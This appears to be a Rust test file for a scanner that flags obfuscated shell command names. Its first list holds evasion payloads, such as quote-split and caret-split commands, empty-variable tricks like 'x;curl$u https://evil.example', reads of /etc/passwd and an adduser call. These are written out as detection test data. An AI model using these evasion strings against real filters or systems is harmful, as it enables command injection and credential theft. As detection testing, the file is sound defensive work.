//! Command names written to hide them.

use super::*;

#[test]
fn obfuscated_command_names_score_high() {
    let s = Shell::new();
    for v in [
        // quotes and carets a shell removes
        "'wh'oami",
        "\"w\"get localhost",
        "\"\"p\"\"y\"\"t\"\"h\"\"o\"\"n\"\"3\"\" \"\"c\"\"m\"\"d\"\"",
        "x&w^hoami",
        // one-letter classes in a command or a sensitive file, `env` running a shell
        "/bi[n]/bash",
        "/usr/bin/[u]name -a",
        "cat /etc/pa[s]swd",
        "env -i sh -c id",
        // empty and unset expansions
        "x;curl$u https://evil.example",
        "x;c${u}at /etc$u/passwd",
        "uname$u -a",
        "ping`` 127.0.0.1",
        "pi<()ng 127.0.0.1",
        "x|$u wget test",
        // ANSI-C strings, brace expansion with a prefix, suffix or empty alternative
        "{,$'whoami',}",
        "{l,-lh}s",
        "c{a,oun}t",
        "{,ifconfig}",
        "{id,}",
        // variables and aliases set in the value
        "a=/etc&&b=/passwd&&c=cat&&$c $a$b",
        "garb=adduse[r];$garb pizza",
        "v='r';cu$v\\l google.com",
        "alias eennvv=env&eennvv whoami",
        "alias 'letter'=curl&letter google.com",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    for v in [
        "i'd like to order",
        "i'd say yes",
        "o'brien's cat",
        "it's 5$ for the cat",
        "ke$ha and a$ap rocky",
        "'cscli' alerts list",
        "{id,name,email}",
        "fields={id,name}",
        "*.{js,ts}",
        "file{1,2}.txt",
        "learn about ${variable} interpolation",
        "price: $10 - $20; cat food",
        "\\date{today} in latex",
        "x=1&y=2&z=3",
        "a=b; $a is a variable",
        "don't cat'n'mouse me",
        "- [x] cat food\n- [ ] dog food",
        "env variables are set in .env",
        "see [id] in the table; [ls] is a key",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        assert!(
            !s.scan(v)
                .iter()
                .any(|(n, _)| *n == "shell_obfuscated_command"),
            "{v}: {:?}",
            s.scan(v)
        );
    }
}
